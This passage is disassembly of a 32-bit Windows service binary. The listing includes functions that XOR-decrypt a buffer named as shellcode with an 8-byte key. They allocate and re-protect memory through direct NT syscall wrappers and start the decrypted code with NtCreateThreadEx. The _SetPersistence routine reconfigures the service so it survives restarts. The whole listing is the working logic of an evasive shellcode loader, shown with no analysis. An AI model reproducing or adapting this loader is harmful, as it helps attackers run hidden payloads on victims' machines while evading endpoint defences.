     1c8: 39 15 00 00 00 00            	cmpl	%edx, 0x0
			000001ca:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     1ce: 7e 1a                        	jle	0x1ea <_SvcMain+0x1ea>
     1d0: 8b 4d b8                     	movl	-0x48(%ebp), %ecx
     1d3: 8a 98 00 00 00 00            	movb	(%eax), %bl
			000001d5:  IMAGE_REL_I386_DIR32	_KEY_BUFFER
     1d9: 01 d1                        	addl	%edx, %ecx
     1db: 30 19                        	xorb	%bl, (%ecx)
     1dd: 83 f8 07                     	cmpl	$0x7, %eax
     1e0: 74 03                        	je	0x1e5 <_SvcMain+0x1e5>
     1e2: 40                           	incl	%eax
     1e3: eb 02                        	jmp	0x1e7 <_SvcMain+0x1e7>
     1e5: 31 c0                        	xorl	%eax, %eax
     1e7: 42                           	incl	%edx
     1e8: eb de                        	jmp	0x1c8 <_SvcMain+0x1c8>
     1ea: 8d 45 b4                     	leal	-0x4c(%ebp), %eax
     1ed: c7 44 24 0c 20 00 00 00      	movl	$0x20, 0xc(%esp)
     1f5: 89 44 24 10                  	movl	%eax, 0x10(%esp)
     1f9: 8b 45 a4                     	movl	-0x5c(%ebp), %eax
     1fc: 89 7c 24 08                  	movl	%edi, 0x8(%esp)
     200: 89 74 24 04                  	movl	%esi, 0x4(%esp)
     204: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     20b: ff d0                        	calll	*%eax
     20d: 8b 45 b8                     	movl	-0x48(%ebp), %eax
     210: 83 ec 14                     	subl	$0x14, %esp
     213: 89 44 24 10                  	movl	%eax, 0x10(%esp)
     217: 8d 45 c0                     	leal	-0x40(%ebp), %eax
     21a: 89 04 24                     	movl	%eax, (%esp)
     21d: 8b 45 9c                     	movl	-0x64(%ebp), %eax
     220: c7 44 24 28 00 00 00 00      	movl	$0x0, 0x28(%esp)
     228: c7 44 24 24 00 00 02 00      	movl	$0x20000, 0x24(%esp)    # imm = 0x20000
     230: c7 44 24 20 00 00 02 00      	movl	$0x20000, 0x20(%esp)    # imm = 0x20000
     238: c7 44 24 1c 00 00 00 00      	movl	$0x0, 0x1c(%esp)
     240: c7 44 24 18 00 00 00 00      	movl	$0x0, 0x18(%esp)
     248: c7 44 24 14 00 00 00 00      	movl	$0x0, 0x14(%esp)
     250: c7 44 24 0c ff ff ff ff      	movl	$0xffffffff, 0xc(%esp)  # imm = 0xFFFFFFFF
     258: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     260: c7 44 24 04 ff 03 1f 00      	movl	$0x1f03ff, 0x4(%esp)    # imm = 0x1F03FF
     268: ff d0                        	calll	*%eax
     26a: 8b 45 a0                     	movl	-0x60(%ebp), %eax
     26d: 83 ec 2c                     	subl	$0x2c, %esp
     270: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     278: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
     280: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     287: ff d0                        	calll	*%eax
     289: 83 ec 0c                     	subl	$0xc, %esp
     28c: e9 6f 01 00 00               	jmp	0x400 <_SvcMain+0x400>
     291: 0f b7 45 98                  	movzwl	-0x68(%ebp), %eax
     295: 89 54 24 1c                  	movl	%edx, 0x1c(%esp)
     299: c7 44 24 14 04 00 00 00      	movl	$0x4, 0x14(%esp)
     2a1: 89 44 24 18                  	movl	%eax, 0x18(%esp)
     2a5: 8d 45 bc                     	leal	-0x44(%ebp), %eax
     2a8: 89 44 24 0c                  	movl	%eax, 0xc(%esp)
     2ac: 8d 45 b8                     	leal	-0x48(%ebp), %eax
     2af: c7 44 24 10 00 30 00 00      	movl	$0x3000, 0x10(%esp)     # imm = 0x3000
     2b7: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     2bf: 89 44 24 04                  	movl	%eax, 0x4(%esp)
     2c3: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     2ca: e8 00 00 00 00               	calll	0x2cf <_SvcMain+0x2cf>
			000002cb:  IMAGE_REL_I386_REL32	_WarCallNtAllocateVirtualMemory
     2cf: 8b 45 b8                     	movl	-0x48(%ebp), %eax
     2d2: 85 c0                        	testl	%eax, %eax
     2d4: 0f 84 26 01 00 00            	je	0x400 <_SvcMain+0x400>
     2da: 8b 15 00 00 00 00            	movl	0x0, %edx
			000002dc:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     2e0: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
			000002e4:  IMAGE_REL_I386_DIR32	_SHELLCODE_BUFFER
     2e8: 89 04 24                     	movl	%eax, (%esp)
     2eb: 89 54 24 08                  	movl	%edx, 0x8(%esp)
     2ef: e8 00 00 00 00               	calll	0x2f4 <_SvcMain+0x2f4>
			000002f0:  IMAGE_REL_I386_REL32	.text$task_memcpy
     2f4: a1 00 00 00 00               	movl	0x0, %eax
			000002f5:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     2f9: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
     301: c7 04 24 00 00 00 00         	movl	$0x0, (%esp)
			00000304:  IMAGE_REL_I386_DIR32	_SHELLCODE_BUFFER
     308: 89 44 24 08                  	movl	%eax, 0x8(%esp)
     30c: e8 00 00 00 00               	calll	0x311 <_SvcMain+0x311>
			0000030d:  IMAGE_REL_I386_REL32	.text$task_memset
     311: 31 c0                        	xorl	%eax, %eax
     313: 31 d2                        	xorl	%edx, %edx
     315: 39 15 00 00 00 00            	cmpl	%edx, 0x0
			00000317:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     31b: 7e 1a                        	jle	0x337 <_SvcMain+0x337>
     31d: 8b 5d b8                     	movl	-0x48(%ebp), %ebx
     320: 8a 88 00 00 00 00            	movb	(%eax), %cl
			00000322:  IMAGE_REL_I386_DIR32	_KEY_BUFFER
     326: 01 d3                        	addl	%edx, %ebx
     328: 30 0b                        	xorb	%cl, (%ebx)
     32a: 83 f8 07                     	cmpl	$0x7, %eax
     32d: 74 03                        	je	0x332 <_SvcMain+0x332>
     32f: 40                           	incl	%eax
     330: eb 02                        	jmp	0x334 <_SvcMain+0x334>
     332: 31 c0                        	xorl	%eax, %eax
     334: 42                           	incl	%edx
     335: eb de                        	jmp	0x315 <_SvcMain+0x315>
     337: 8b 45 90                     	movl	-0x70(%ebp), %eax
     33a: c7 44 24 0c 20 00 00 00      	movl	$0x20, 0xc(%esp)
     342: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     349: 89 44 24 18                  	movl	%eax, 0x18(%esp)
     34d: 0f b7 45 9a                  	movzwl	-0x66(%ebp), %eax
     351: 89 44 24 14                  	movl	%eax, 0x14(%esp)
     355: 8d 45 b4                     	leal	-0x4c(%ebp), %eax
     358: 89 44 24 10                  	movl	%eax, 0x10(%esp)
     35c: 8d 45 bc                     	leal	-0x44(%ebp), %eax
     35f: 89 44 24 08                  	movl	%eax, 0x8(%esp)
     363: 8d 45 b8                     	leal	-0x48(%ebp), %eax
     366: 89 44 24 04                  	movl	%eax, 0x4(%esp)
     36a: e8 00 00 00 00               	calll	0x36f <_SvcMain+0x36f>
			0000036b:  IMAGE_REL_I386_REL32	_WarCallNtProtectVirtualMemory
     36f: 0f b7 45 94                  	movzwl	-0x6c(%ebp), %eax
     373: 89 74 24 30                  	movl	%esi, 0x30(%esp)
     377: c7 44 24 28 00 00 00 00      	movl	$0x0, 0x28(%esp)
     37f: 89 44 24 2c                  	movl	%eax, 0x2c(%esp)
     383: 8b 45 b8                     	movl	-0x48(%ebp), %eax
     386: c7 44 24 24 00 00 02 00      	movl	$0x20000, 0x24(%esp)    # imm = 0x20000
     38e: 89 44 24 10                  	movl	%eax, 0x10(%esp)
     392: 8d 45 c0                     	leal	-0x40(%ebp), %eax
     395: c7 44 24 20 00 00 02 00      	movl	$0x20000, 0x20(%esp)    # imm = 0x20000
     39d: c7 44 24 1c 00 00 00 00      	movl	$0x0, 0x1c(%esp)
     3a5: c7 44 24 18 00 00 00 00      	movl	$0x0, 0x18(%esp)
     3ad: c7 44 24 14 00 00 00 00      	movl	$0x0, 0x14(%esp)
     3b5: c7 44 24 0c ff ff ff ff      	movl	$0xffffffff, 0xc(%esp)  # imm = 0xFFFFFFFF
     3bd: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     3c5: c7 44 24 04 ff 03 1f 00      	movl	$0x1f03ff, 0x4(%esp)    # imm = 0x1F03FF
     3cd: 89 04 24                     	movl	%eax, (%esp)
     3d0: e8 00 00 00 00               	calll	0x3d5 <_SvcMain+0x3d5>
			000003d1:  IMAGE_REL_I386_REL32	_WarCallNtCreateThreadEx
     3d5: 8b 45 8c                     	movl	-0x74(%ebp), %eax
     3d8: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     3e0: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
     3e8: 89 44 24 10                  	movl	%eax, 0x10(%esp)
     3ec: 0f b7 45 96                  	movzwl	-0x6a(%ebp), %eax
     3f0: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     3f7: 89 44 24 0c                  	movl	%eax, 0xc(%esp)
     3fb: e8 00 00 00 00               	calll	0x400 <_SvcMain+0x400>
			000003fc:  IMAGE_REL_I386_REL32	_WarCallNtWaitForSingleObject
     400: 8d 65 f4                     	leal	-0xc(%ebp), %esp
     403: 31 c0                        	xorl	%eax, %eax
     405: 5b                           	popl	%ebx
     406: 5e                           	popl	%esi
     407: 5f                           	popl	%edi
     408: 5d                           	popl	%ebp
     409: c3                           	retl
     40a: 90                           	nop
     40b: 90                           	nop

Disassembly of section .text$SetPersistence:

00000000 <_SetPersistence>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 56                           	pushl	%esi
       4: 53                           	pushl	%ebx
       5: 83 ec 40                     	subl	$0x40, %esp
       8: c7 45 f4 00 00 00 00         	movl	$0x0, -0xc(%ebp)
			0000000b:  IMAGE_REL_I386_DIR32	_SERVICE_DESCR
       f: c7 44 24 08 3f 00 0f 00      	movl	$0xf003f, 0x8(%esp)     # imm = 0xF003F
      17: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
      1f: c7 04 24 00 00 00 00         	movl	$0x0, (%esp)
      26: ff 15 00 00 00 00            	calll	*0x0
			00000028:  IMAGE_REL_I386_DIR32	__imp__OpenSCManagerA@12
      2c: 83 ec 0c                     	subl	$0xc, %esp
      2f: 85 c0                        	testl	%eax, %eax
      31: 0f 84 a7 00 00 00            	je	0xde <_SetPersistence+0xde>
      37: c7 44 24 08 02 00 00 00      	movl	$0x2, 0x8(%esp)
      3f: 89 c6                        	movl	%eax, %esi
      41: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
			00000045:  IMAGE_REL_I386_DIR32	_SERVICE_NAME
      49: 89 04 24                     	movl	%eax, (%esp)
      4c: ff 15 00 00 00 00            	calll	*0x0
			0000004e:  IMAGE_REL_I386_DIR32	__imp__OpenServiceA@12
      52: 83 ec 0c                     	subl	$0xc, %esp
      55: 89 c3                        	movl	%eax, %ebx
      57: 85 c0                        	testl	%eax, %eax
      59: 75 0c                        	jne	0x67 <_SetPersistence+0x67>
      5b: 89 34 24                     	movl	%esi, (%esp)
      5e: ff 15 00 00 00 00            	calll	*0x0
			00000060:  IMAGE_REL_I386_DIR32	__imp__CloseServiceHandle@4
      64: 50                           	pushl	%eax
      65: eb 77                        	jmp	0xde <_SetPersistence+0xde>
      67: c7 44 24 28 00 00 00 00      	movl	$0x0, 0x28(%esp)
      6f: c7 44 24 24 00 00 00 00      	movl	$0x0, 0x24(%esp)
      77: c7 44 24 20 00 00 00 00      	movl	$0x0, 0x20(%esp)
      7f: c7 44 24 1c 00 00 00 00      	movl	$0x0, 0x1c(%esp)
      87: c7 44 24 18 00 00 00 00      	movl	$0x0, 0x18(%esp)
      8f: c7 44 24 14 00 00 00 00      	movl	$0x0, 0x14(%esp)
      97: c7 44 24 10 00 00 00 00      	movl	$0x0, 0x10(%esp)
      9f: c7 44 24 0c ff ff ff ff      	movl	$0xffffffff, 0xc(%esp)  # imm = 0xFFFFFFFF
      a7: c7 44 24 08 02 00 00 00      	movl	$0x2, 0x8(%esp)
      af: c7 44 24 04 ff ff ff ff      	movl	$0xffffffff, 0x4(%esp)  # imm = 0xFFFFFFFF
      b7: 89 04 24                     	movl	%eax, (%esp)
      ba: ff 15 00 00 00 00            	calll	*0x0
			000000bc:  IMAGE_REL_I386_DIR32	__imp__ChangeServiceConfigA@44
      c0: 8d 45 f4                     	leal	-0xc(%ebp), %eax
      c3: 83 ec 2c                     	subl	$0x2c, %esp
      c6: 89 44 24 08                  	movl	%eax, 0x8(%esp)
      ca: c7 44 24 04 01 00 00 00      	movl	$0x1, 0x4(%esp)
      d2: 89 1c 24                     	movl	%ebx, (%esp)
      d5: ff 15 00 00 00 00            	calll	*0x0
			000000d7:  IMAGE_REL_I386_DIR32	__imp__ChangeServiceConfig2A@12
      db: 83 ec 0c                     	subl	$0xc, %esp
      de: 8d 65 f8                     	leal	-0x8(%ebp), %esp
      e1: 5b                           	popl	%ebx
      e2: 5e                           	popl	%esi
      e3: 5d                           	popl	%ebp
      e4: c3                           	retl
      e5: 90                           	nop
      e6: 90                           	nop
      e7: 90                           	nop

Disassembly of section .text$ServiceMain:

00000000 <_ServiceMain@8>:
       0: 55                           	pushl	%ebp
       1: 89 e5                        	movl	%esp, %ebp
       3: 53                           	pushl	%ebx
       4: 83 ec 14                     	subl	$0x14, %esp
       7: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
			0000000b:  IMAGE_REL_I386_DIR32	.text$ServiceCtrlHandler
       f: c7 04 24 00 00 00 00         	movl	$0x0, (%esp)
			00000012:  IMAGE_REL_I386_DIR32	_SERVICE_NAME
      16: ff 15 00 00 00 00            	calll	*0x0
			00000018:  IMAGE_REL_I386_DIR32	__imp__RegisterServiceCtrlHandlerA@8
      1c: a3 00 00 00 00               	movl	%eax, 0x0
			0000001d:  IMAGE_REL_I386_DIR32	_statusHandle
      21: 53                           	pushl	%ebx
      22: 53                           	pushl	%ebx
      23: 85 c0                        	testl	%eax, %eax
      25: 0f 84 48 01 00 00            	je	0x173 <_ServiceMain@8+0x173>
      2b: c7 05 18 00 00 00 00 00 00 00	movl	$0x0, 0x18
			0000002d:  IMAGE_REL_I386_DIR32	_serviceStatus
      35: 8b 1d 00 00 00 00            	movl	0x0, %ebx
			00000037:  IMAGE_REL_I386_DIR32	__imp__SetServiceStatus@8
      3b: c7 05 00 00 00 00 10 00 00 00	movl	$0x10, 0x0
			0000003d:  IMAGE_REL_I386_DIR32	_serviceStatus
      45: c7 05 04 00 00 00 02 00 00 00	movl	$0x2, 0x4
			00000047:  IMAGE_REL_I386_DIR32	_serviceStatus
      4f: c7 05 14 00 00 00 00 00 00 00	movl	$0x0, 0x14
			00000051:  IMAGE_REL_I386_DIR32	_serviceStatus
      59: c7 05 10 00 00 00 00 00 00 00	movl	$0x0, 0x10
			0000005b:  IMAGE_REL_I386_DIR32	_serviceStatus
      63: c7 05 0c 00 00 00 00 00 00 00	movl	$0x0, 0xc
			00000065:  IMAGE_REL_I386_DIR32	_serviceStatus
      6d: c7 05 08 00 00 00 00 00 00 00	movl	$0x0, 0x8
			0000006f:  IMAGE_REL_I386_DIR32	_serviceStatus
      77: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
			0000007b:  IMAGE_REL_I386_DIR32	_serviceStatus
      7f: 89 04 24                     	movl	%eax, (%esp)
      82: ff d3                        	calll	*%ebx
      84: 51                           	pushl	%ecx
      85: 51                           	pushl	%ecx
      86: 85 c0                        	testl	%eax, %eax
      88: 0f 84 e5 00 00 00            	je	0x173 <_ServiceMain@8+0x173>
      8e: c7 44 24 0c 00 00 00 00      	movl	$0x0, 0xc(%esp)
      96: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
      9e: c7 44 24 04 01 00 00 00      	movl	$0x1, 0x4(%esp)
      a6: c7 04 24 00 00 00 00         	movl	$0x0, (%esp)
      ad: ff 15 00 00 00 00            	calll	*0x0
			000000af:  IMAGE_REL_I386_DIR32	__imp__CreateEventA@16
      b3: a3 00 00 00 00               	movl	%eax, 0x0
			000000b4:  IMAGE_REL_I386_DIR32	.data$css_ServiceStopEvent
      b8: 83 ec 10                     	subl	$0x10, %esp
      bb: 85 c0                        	testl	%eax, %eax
      bd: 75 2b                        	jne	0xea <_ServiceMain@8+0xea>
      bf: c7 05 08 00 00 00 00 00 00 00	movl	$0x0, 0x8
			000000c1:  IMAGE_REL_I386_DIR32	_serviceStatus
      c9: c7 05 04 00 00 00 01 00 00 00	movl	$0x1, 0x4
			000000cb:  IMAGE_REL_I386_DIR32	_serviceStatus
      d3: ff 15 00 00 00 00            	calll	*0x0
			000000d5:  IMAGE_REL_I386_DIR32	__imp__GetLastError@0
      d9: c7 05 14 00 00 00 01 00 00 00	movl	$0x1, 0x14
			000000db:  IMAGE_REL_I386_DIR32	_serviceStatus
      e3: a3 0c 00 00 00               	movl	%eax, 0xc
			000000e4:  IMAGE_REL_I386_DIR32	_serviceStatus
      e8: eb 72                        	jmp	0x15c <_ServiceMain@8+0x15c>
      ea: a1 00 00 00 00               	movl	0x0, %eax
			000000eb:  IMAGE_REL_I386_DIR32	_statusHandle
      ef: c7 05 08 00 00 00 01 00 00 00	movl	$0x1, 0x8
			000000f1:  IMAGE_REL_I386_DIR32	_serviceStatus
      f9: c7 05 04 00 00 00 04 00 00 00	movl	$0x4, 0x4
			000000fb:  IMAGE_REL_I386_DIR32	_serviceStatus
     103: c7 05 14 00 00 00 00 00 00 00	movl	$0x0, 0x14
			00000105:  IMAGE_REL_I386_DIR32	_serviceStatus
     10d: c7 05 0c 00 00 00 00 00 00 00	movl	$0x0, 0xc
			0000010f:  IMAGE_REL_I386_DIR32	_serviceStatus
     117: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
			0000011b:  IMAGE_REL_I386_DIR32	_serviceStatus
     11f: 89 04 24                     	movl	%eax, (%esp)
     122: ff d3                        	calll	*%ebx
     124: 52                           	pushl	%edx
     125: 52                           	pushl	%edx
     126: 85 c0                        	testl	%eax, %eax
     128: 74 49                        	je	0x173 <_ServiceMain@8+0x173>
     12a: e8 00 00 00 00               	calll	0x12f <_ServiceMain@8+0x12f>
			0000012b:  IMAGE_REL_I386_REL32	.text$SetPersistence
     12f: e8 00 00 00 00               	calll	0x134 <_ServiceMain@8+0x134>
			00000130:  IMAGE_REL_I386_REL32	.text$SvcMain
     134: c7 05 0c 00 00 00 00 00 00 00	movl	$0x0, 0xc
			00000136:  IMAGE_REL_I386_DIR32	_serviceStatus
     13e: c7 05 08 00 00 00 00 00 00 00	movl	$0x0, 0x8
			00000140:  IMAGE_REL_I386_DIR32	_serviceStatus
     148: c7 05 04 00 00 00 01 00 00 00	movl	$0x1, 0x4
			0000014a:  IMAGE_REL_I386_DIR32	_serviceStatus
     152: c7 05 14 00 00 00 03 00 00 00	movl	$0x3, 0x14
			00000154:  IMAGE_REL_I386_DIR32	_serviceStatus
     15c: a1 00 00 00 00               	movl	0x0, %eax
			0000015d:  IMAGE_REL_I386_DIR32	_statusHandle
     161: c7 45 0c 00 00 00 00         	movl	$0x0, 0xc(%ebp)
			00000164:  IMAGE_REL_I386_DIR32	_serviceStatus
     168: 89 45 08                     	movl	%eax, 0x8(%ebp)
     16b: 89 d8                        	movl	%ebx, %eax
     16d: 8b 5d fc                     	movl	-0x4(%ebp), %ebx
     170: c9                           	leave
     171: ff e0                        	jmpl	*%eax
     173: 8b 5d fc                     	movl	-0x4(%ebp), %ebx
     176: c9                           	leave
     177: c2 08 00                     	retl	$0x8
     17a: 90                           	nop
     17b: 90                           	nop

Disassembly of section .text.startup.main:

00000000 <_main>:
       0: 8d 4c 24 04                  	leal	0x4(%esp), %ecx
       4: 83 e4 f0                     	andl	$-0x10, %esp
       7: ff 71 fc                     	pushl	-0x4(%ecx)
       a: 55                           	pushl	%ebp
       b: 89 e5                        	movl	%esp, %ebp
       d: 57                           	pushl	%edi
       e: 56                           	pushl	%esi
       f: 8d 7d d8                     	leal	-0x28(%ebp), %edi
      12: be 00 00 00 00               	movl	$0x0, %esi
			00000013:  IMAGE_REL_I386_DIR32	.data
      17: 51                           	pushl	%ecx
      18: 83 ec 2c                     	subl	$0x2c, %esp
      1b: e8 00 00 00 00               	calll	0x20 <_main+0x20>
			0000001c:  IMAGE_REL_I386_REL32	___main
      20: b9 04 00 00 00               	movl	$0x4, %ecx
      25: 8d 45 d8                     	leal	-0x28(%ebp), %eax
      28: f3 a5                        	rep		movsl	(%esi), %es:(%edi)
      2a: 89 04 24                     	movl	%eax, (%esp)
      2d: ff 15 00 00 00 00            	calll	*0x0
			0000002f:  IMAGE_REL_I386_DIR32	__imp__StartServiceCtrlDispatcherA@4
      33: 85 c0                        	testl	%eax, %eax
      35: 52                           	pushl	%edx
      36: 0f 95 c0                     	setne	%al
      39: 8d 65 f4                     	leal	-0xc(%ebp), %esp
      3c: 59                           	popl	%ecx
      3d: 0f b6 c0                     	movzbl	%al, %eax
      40: 5e                           	popl	%esi
      41: 5f                           	popl	%edi
      42: 5d                           	popl	%ebp
      43: 8d 61 fc                     	leal	-0x4(%ecx), %esp
      46: c3                           	retl
      47: 90                           	nop
